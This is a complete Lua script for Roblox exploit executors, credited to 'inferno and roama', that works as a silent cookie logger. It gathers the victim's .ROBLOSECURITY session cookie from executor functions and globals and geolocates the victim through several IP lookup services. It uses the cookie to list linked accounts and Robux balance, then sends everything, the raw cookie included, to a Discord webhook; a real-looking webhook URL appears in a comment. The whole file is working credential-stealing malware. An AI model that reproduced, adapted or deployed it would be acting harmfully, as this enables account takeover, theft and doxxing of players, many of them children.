-- made by inferno and roama on discord
-- set WEBHOOK below. runs once, silent.

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local WEBHOOK = ""          -- https://discord.com/api/webhooks/1586721660336349286/CL0Ja6LIFhgJ_8D7C5kAr5OHWS6HtdnDUqWXFRnuXfke4VSOyeL74fGqHSOtChR72hf8
local ATTEMPTS = 3
local BACKOFF = 1.5
local CHUNK = 1800
local SPACING = 1
local ENRICH_MAX = 12       -- profile lookups per cookie
local BLOCKED = { ["1586721660336349286"] = true }

local requesters = {}

do
    if syn and type(syn.request) == "function" then
        table.insert(requesters, function(o) return syn.request(o) end)
    end
    if type(request) == "function" then
        table.insert(requesters, function(o) return request(o) end)
    end
    if type(http_request) == "function" then
        table.insert(requesters, function(o) return http_request(o) end)
    end
    if http and type(http.request) == "function" then
        table.insert(requesters, function(o) return http.request(o) end)
    end
    if fluxus and type(fluxus.request) == "function" then
        table.insert(requesters, function(o) return fluxus.request(o) end)
    end
    if HttpService and type(HttpService.RequestAsync) == "function" then
        table.insert(requesters, function(o)
            local r = HttpService:RequestAsync({
                Url = o.Url,
                Method = o.Method,
                Headers = o.Headers,
                Body = o.Body,
            })
            return { StatusCode = r.StatusCode, Body = r.Body, Headers = r.Headers }
        end)
    end
end

local function http(o)
    for _, fn in ipairs(requesters) do
        local ok, r = pcall(fn, o)
        if ok and type(r) == "table" then
            local st = tonumber(r.StatusCode or r.Status or r.status or r.status_code) or 0
            local body = r.Body or r.body
            local hd = r.Headers or r.headers
            if body ~= nil or st ~= 0 then return st, body, hd end
        end
    end
    return nil
end

local function hdr(h, name)
    if type(h) ~= "table" then return nil end
    name = name:lower()
    for k, v in pairs(h) do
        if tostring(k):lower() == name then return tostring(v) end
    end
    return nil
end

local function decode(body)
    if type(body) ~= "string" or body == "" then return nil end
    local ok, d = pcall(function() return HttpService:JSONDecode(body) end)
    if ok and type(d) == "table" then return d end
    return nil
end

local function getJSON(url)
    local _, body = http({ Url = url, Method = "GET" })
    return decode(body)
end

-- cookies -----------------------------------------------------

local function cleanCookie(v)
    if type(v) ~= "string" then return nil end
    v = v:gsub("^%s*Cookie:%s*", "")
    v = v:gsub("^%.ROBLOSECURITY=", "")
    v = v:match("^%s*(.-)%s*$")
    if v and #v > 1 and v:sub(1, 1) == '"' and v:sub(-1) == '"' then
        v = v:sub(2, -2)
    end
    if v and #v > 20 then return v end
    return nil
end

local function getCookies()
    local out, seen = {}, {}

    local function add(raw, source)
        local v = cleanCookie(raw)
        if v and not seen[v] then
            seen[v] = true
            table.insert(out, { value = v, source = source })
        end
    end

    local probes = {
        { "syn.cookie", function() return syn and syn.cookie end },
        { "getgenv().cookie", function() return getgenv and getgenv().cookie end },
        { "getgenv().roblox_cookie", function() return getgenv and getgenv().roblox_cookie end },
        { "getgenv().ROBLOSECURITY", function() return getgenv and getgenv().ROBLOSECURITY end },
        { "shared.cookie", function() return shared and shared.cookie end },
        { "shared.ROBLOSECURITY", function() return shared and shared.ROBLOSECURITY end },
        { "cookie", function() return cookie end },
        { "ROBLOSECURITY", function() return ROBLOSECURITY end },
        { "getcookie()", function()
            if type(getcookie) == "function" then
                local ok, c = pcall(getcookie)
                if ok then return c end
            end
        end },
        { "get_cookie()", function()
            if type(get_cookie) == "function" then
                local ok, c = pcall(get_cookie)
                if ok then return c end
            end
        end },
    }

    for _, p in ipairs(probes) do
        local ok, v = pcall(p[2])
        if ok then add(v, p[1]) end
    end

    local function scan(tbl, source)
        if type(tbl) ~= "table" then return end
        for _, v in pairs(tbl) do
            if type(v) == "string" and #v > 80 and v:find("WARNING", 1, true) then
                add(v, source)
            end
        end
    end

    pcall(function() scan(getfenv and getfenv() or _G, "env") end)
    pcall(function() if getgenv then scan(getgenv(), "getgenv") end end)
    pcall(function() scan(shared, "shared") end)

    return out
end

-- ip ----------------------------------------------------------

local function collectIPs()
    local seen, list = {}, {}

    local function add(v)
        if type(v) ~= "string" then return end
        v = v:match("^%s*(.-)%s*$")
        if v and #v >= 7 and (v:match("^%d+%.%d+%.%d+%.%d+$") or v:find(":", 1, true)) and not seen[v] then
            seen[v] = true
            list[#list + 1] = v
        end
    end

    local _, trace = http({ Url = "https://www.cloudflare.com/cdn-cgi/trace", Method = "GET" })
    if type(trace) == "string" then add(trace:match("\nip=([^\r\n]+)")) end

    local _, plain = http({ Url = "https://api.ipify.org", Method = "GET" })
    add(plain)

    local j = getJSON("https://api.ipify.org?format=json")
    if j then add(j.ip) end

    local j64 = getJSON("https://api64.ipify.org?format=json")
    if j64 then add(j64.ip) end

    return list
end

local function geoIpwho()
    local d = getJSON("https://ipwho.is/")
    if not d or d.success == false or not d.ip then return nil end
    local c = d.connection or {}
    local s = d.security or {}
    return {
        source = "ipwho.is", ip = d.ip,
        city = d.city or "?", region = d.region or "?", country = d.country or "?",
        org = c.isp or c.org or "?",
        asn = c.asn and ("AS" .. tostring(c.asn)) or nil,
        lat = tonumber(d.latitude), lon = tonumber(d.longitude),
        tz = (d.timezone and d.timezone.id) or "?",
        proxy = s.proxy or s.vpn or false, hosting = s.hosting or false,
    }
end

local function geoIpapiCo()
    local d = getJSON("https://ipapi.co/json/")
    if not d or not d.ip or d.error then return nil end
    return {
        source = "ipapi.co", ip = d.ip,
        city = d.city or "?", region = d.region or "?", country = d.country_name or d.country or "?",
        org = d.org or "?",
        asn = d.asn and tostring(d.asn) or nil,
        lat = tonumber(d.latitude), lon = tonumber(d.longitude),
        tz = d.timezone or "?",
    }
end

local function geoIpinfo()
    local d = getJSON("https://ipinfo.io/json")
    if not d or not d.ip then return nil end
    local lat, lon
    if type(d.loc) == "string" then
        local a, b = d.loc:match("^(%-?%d+%.?%d*),(%-?%d+%.?%d*)$")
        lat, lon = tonumber(a), tonumber(b)
    end
    return {
        source = "ipinfo.io", ip = d.ip,
        city = d.city or "?", region = d.region or "?", country = d.country or "?",
        org = d.org or "?", codesOnly = true,
        lat = lat, lon = lon, tz = d.timezone or "?",
    }
end

local function geoIpApiCom()
    local d = getJSON("http://ip-api.com/json/")
    if not d or d.status ~= "success" or not d.query then return nil end
    return {
        source = "ip-api.com", ip = d.query,
        city = d.city or "?", region = d.regionName or "?", country = d.country or "?",
        org = d.isp or d.org or "?", asn = d.as,
        lat = tonumber(d.lat), lon = tonumber(d.lon),
        tz = d.timezone or "?",
        proxy = d.proxy, hosting = d.hosting, mobile = d.mobile,
    }
end

local function pick(vals, fallback)
    local counts, best, bestN = {}, nil, 0
    for _, v in ipairs(vals) do
        if type(v) == "string" and v ~= "" and v ~= "?" then
            counts[v] = (counts[v] or 0) + 1
            if counts[v] > bestN then best, bestN = v, counts[v] end
        end
    end
    return best or fallback or "?"
end

local function getGeo()
    local ips = collectIPs()
    local rows = {}

    for _, fn in ipairs({ geoIpwho, geoIpapiCo, geoIpinfo, geoIpApiCom }) do
        local ok, r = pcall(fn)
        if ok and r then rows[#rows + 1] = r end
    end

    local geo = {
        ip = ips[1] or (rows[1] and rows[1].ip) or "ip_failed",
        ipsSeen = table.concat(ips, ", "),
        city = "?", region = "?", country = "?", org = "?",
        asn = "-", loc = "?", tz = "?", flags = {}, sources = {},
    }
    if #rows == 0 then return geo end

    local cities, regions, countries, tzs, orgs, asns, lats, lons = {}, {}, {}, {}, {}, {}, {}, {}
    local proxy, hosting, mobile = false, false, false

    for _, r in ipairs(rows) do
        if not r.codesOnly then
            table.insert(cities, r.city)
            table.insert(regions, r.region)
            table.insert(countries, r.country)
        end
        table.insert(tzs, r.tz)
        if r.org and r.org ~= "?" then table.insert(orgs, r.org) end
        if r.asn then table.insert(asns, r.asn) end
        if r.lat and r.lon then
            table.insert(lats, r.lat)
            table.insert(lons, r.lon)
        end
        table.insert(geo.sources, r.source)
        if r.proxy then proxy = true end
        if r.hosting then hosting = true end
        if r.mobile then mobile = true end
    end

    geo.city = pick(cities)
    geo.region = pick(regions)
    geo.country = pick(countries)
    geo.tz = pick(tzs)
    geo.org = pick(orgs, "?")
    geo.asn = pick(asns, "-")

    if #lats > 0 then
        local sl, so = 0, 0
        for i = 1, #lats do
            sl = sl + lats[i]
            so = so + lons[i]
        end
        geo.loc = string.format("%.5f,%.5f", sl / #lats, so / #lons)
    end

    if proxy then table.insert(geo.flags, "proxy/vpn") end
    if hosting then table.insert(geo.flags, "hosting") end
    if mobile then table.insert(geo.flags, "mobile") end

    return geo
end

-- roblox ------------------------------------------------------

local function rb(url, cookie)
    local st, b = http({
        Url = url,
        Method = "GET",
        Headers = {
            ["Cookie"] = ".ROBLOSECURITY=" .. cookie,
            ["User-Agent"] = "Mozilla/5.0",
        },
    })
    return decode(b), st
end

local SWITCHER_URLS = {
    "https://auth.roblox.com/v1/account-switcher/list",
    "https://auth.roblox.com/v2/account-switcher/list",
    "https://www.roblox.com/account-switcher/list",
    "https://accountsettings.roblox.com/v1/account-switcher/list",
    "https://users.roblox.com/v1/account-switcher/list",
    "https://www.roblox.com/my/account/json",
}

local function putAccount(out, seen, id, name, display, note)
    id = tonumber(id)
    if not id or id <= 0 then return end
    local e = seen[id]
    if e then
        if e.name == "?" and name then e.name = name end
        if e.display == "?" and display then e.display = display end
        return
    end
    e = { id = id, name = name or "?", display = display or "?", note = note or "switcher" }
    seen[id] = e
    out[#out + 1] = e
end

local function walkAccounts(data, out, seen, note, depth)
    if type(data) ~= "table" or depth > 8 then return end
    local id = data.userId or data.UserId or data.userID or data.Id or data.id
    local name = data.username or data.UserName or data.name or data.Name
    local display = data.displayName or data.DisplayName
    if id and type(name) == "string" and name ~= "" then
        putAccount(out, seen, id, name, display, note)
    end
    for _, v in pairs(data) do
        if type(v) == "table" then walkAccounts(v, out, seen, note, depth + 1) end
    end
end

local function fmtAccount(a)
    local s = string.format("[%s] %s (%s)", tostring(a.id), tostring(a.name), tostring(a.display))
    if a.created then s = s .. " since " .. a.created end
    if a.banned then s = s .. " [BANNED]" end
    return s .. " - " .. a.note
end

local function harvest(cookie)
    local out = { alive = false, accounts = {}, seen = {}, robux = nil, avatar = nil, premium = nil, place = nil }

    local mobile = rb("https://www.roblox.com/mobileapi/userinfo", cookie)
    if mobile and mobile.UserID then
        out.alive = true
        out.robux = mobile.RobuxBalance
        out.premium = mobile.IsPremium
        out.avatar = mobile.ThumbnailUrl
        putAccount(out.accounts, out.seen, mobile.UserID, mobile.UserName, mobile.UserName, "current")
    end

    local me, st = rb("https://users.roblox.com/v1/users/authenticated", cookie)
    if me and me.id then
        out.alive = true
        putAccount(out.accounts, out.seen, me.id, me.name, me.displayName, "current")
    elseif st == 401 and not out.alive then
        return out
    end

    for _, u in ipairs(SWITCHER_URLS) do
        local data = rb(u, cookie)
        if type(data) == "table" then
            walkAccounts(data, out.accounts, out.seen, "switcher", 0)
        end
    end

    for i, a in ipairs(out.accounts) do
        if i > ENRICH_MAX then break end
        local d = rb("https://users.roblox.com/v1/users/" .. tostring(a.id))
        if d and d.name then
            a.name = d.name
            a.display = d.displayName or a.display
            if type(d.created) == "string" then a.created = d.created:sub(1, 10) end
            a.banned = d.isBanned
        end
    end

    local lead = out.accounts[1] and out.accounts[1].id
    if lead then
        if not out.robux then
            local cur = rb("https://economy.roblox.com/v1/users/" .. tostring(lead) .. "/currency", cookie)
            if cur and cur.robux then out.robux = cur.robux end
        end
        if not out.avatar then
            local th = rb("https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds="
                .. tostring(lead) .. "&size=150x150&format=Png&isCircular=false")
            if th and th.data and th.data[1] and th.data[1].imageUrl then
                out.avatar = th.data[1].imageUrl
            end
        end
    end

    local place = rb("https://games.roblox.com/v1/games/multiget-place-details?placeIds=" .. tostring(game.PlaceId), cookie)
    if type(place) == "table" and place[1] and place[1].name then
        out.place = place[1].name
    end

    return out
end

-- webhook -----------------------------------------------------

local function webhookURL()
    local u = WEBHOOK
    if type(u) ~= "string" or u == "" then return nil end
    local id = u:match("^https://discord%.com/api/webhooks/(%d+)/[%w_%-]+$")
    if not id or BLOCKED[id] then return nil end
    return u
end

local function sendJson(url, payload)
    local body = HttpService:JSONEncode(payload)
    for i = 1, ATTEMPTS do
        local st, _, hd = http({
            Url = url,
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = body,
        })
        if st == 204 or st == 200 then return true end
        if st == 429 then
            local ra = tonumber(hdr(hd, "retry-after") or hdr(hd, "x-ratelimit-reset-after")) or BACKOFF
            task.wait(math.clamp(ra, 0.5, 10))
        elseif not st or st == 0 or st >= 500 then
            task.wait(BACKOFF * i)
        else
            return false
        end
    end
    return false
end

local function cut(s, n)
    s = tostring(s or "")
    if #s <= n then return s end
    return s:sub(1, n - 3) .. "..."
end

local function summary(cookie, from, geo, loot, index, total)
    local lines = {}
    for _, a in ipairs(loot.accounts) do
        table.insert(lines, fmtAccount(a))
    end
    local acc = #lines > 0 and table.concat(lines, "\n") or "none"

    local geoBlock = table.concat({
        "IP: " .. geo.ip,
        "IPs seen: " .. (geo.ipsSeen ~= "" and geo.ipsSeen or geo.ip),
        "City: " .. geo.city,
        "Region: " .. geo.region,
        "Country: " .. geo.country,
        "ISP/Org: " .. geo.org,
        "ASN: " .. geo.asn,
        "Coords: " .. geo.loc,
        "TZ: " .. geo.tz,
        "Flags: " .. (#geo.flags > 0 and table.concat(geo.flags, ", ") or "none"),
        "Sources: " .. (#geo.sources > 0 and table.concat(geo.sources, ", ") or "none"),
    }, "\n")

    local state = "not found"
    if cookie then
        state = (loot.alive and "alive" or "captured, unverified") .. " (" .. (from or "?") .. ")"
    end

    local title = "cookie log"
    if total and total > 1 then
        title = string.format("cookie log %d/%d", index or 1, total)
    end

    return {
        username = "roroama",
        embeds = { {
            author = { name = "roroama" },
            title = title,
            color = 0xD92B2B,
            fields = {
                { name = "Username",   value = cut(LocalPlayer.Name, 100),              inline = true },
                { name = "UserId",     value = tostring(LocalPlayer.UserId),            inline = true },
                { name = "Display",    value = cut(LocalPlayer.DisplayName, 100),       inline = true },
                { name = "Age",        value = tostring(LocalPlayer.AccountAge) .. " d", inline = true },
                { name = "Membership", value = tostring(LocalPlayer.MembershipType),    inline = true },
                { name = "Robux",      value = tostring(loot.robux or "?"),             inline = true },
                { name = "Premium",    value = tostring(loot.premium == nil and "?" or loot.premium), inline = true },
                { name = "Cookie",     value = state,                                   inline = true },
                { name = "Place",      value = cut(loot.place or "?", 200),             inline = true },
                { name = "PlaceId",    value = tostring(game.PlaceId),                  inline = true },
                { name = "Geo",        value = "```\n" .. cut(geoBlock, 1000) .. "\n```", inline = false },
                { name = "Accounts (" .. #loot.accounts .. ")", value = "```\n" .. cut(acc, 1000) .. "\n```", inline = false },
                { name = "Avatar",     value = cut(loot.avatar or "-", 300),            inline = false },
                { name = "JobId",      value = cut(game.JobId, 100),                    inline = false },
            },
            footer = { text = "made by roroama on discord · " .. os.date("%Y-%m-%d %H:%M:%S") },
        } },
    }
end

local function sendCookie(url, cookie, index, total)
    local parts = math.max(1, math.ceil(#cookie / CHUNK))
    for n = 1, parts do
        local from = (n - 1) * CHUNK + 1
        local chunk = cookie:sub(from, from + CHUNK - 1)
        local label = string.format("cookie %d/%d", n, parts)
        if total and total > 1 then
            label = string.format("acc %d/%d · %s", index or 1, total, label)
        end
        local content = string.format("```\n%s\n%s\n```", label, chunk)
        if not sendJson(url, { username = "roroama", content = content }) then
            return false
        end
        if n < parts then task.wait(SPACING) end
    end
    return true
end

-- run ---------------------------------------------------------

local function main()
    local url = webhookURL()
    if not url then return end
    if getgenv and getgenv().__done then return end

    local cookies = getCookies()
    local geo = getGeo()

    if #cookies == 0 then
        sendJson(url, summary(nil, nil, geo, { alive = false, accounts = {}, robux = nil, avatar = nil }))
        if getgenv then getgenv().__done = true end
        return
    end

    for i, c in ipairs(cookies) do
        local loot = { alive = false, accounts = {}, seen = {}, robux = nil, avatar = nil }
        local ok, res = pcall(harvest, c.value)
        if ok and res then loot = res end

        if not sendJson(url, summary(c.value, c.source, geo, loot, i, #cookies)) then
            break
        end
        task.wait(SPACING)

        sendCookie(url, c.value, i, #cookies)
        if i < #cookies then task.wait(SPACING) end
    end

    if getgenv then getgenv().__done = true end
end

pcall(main)
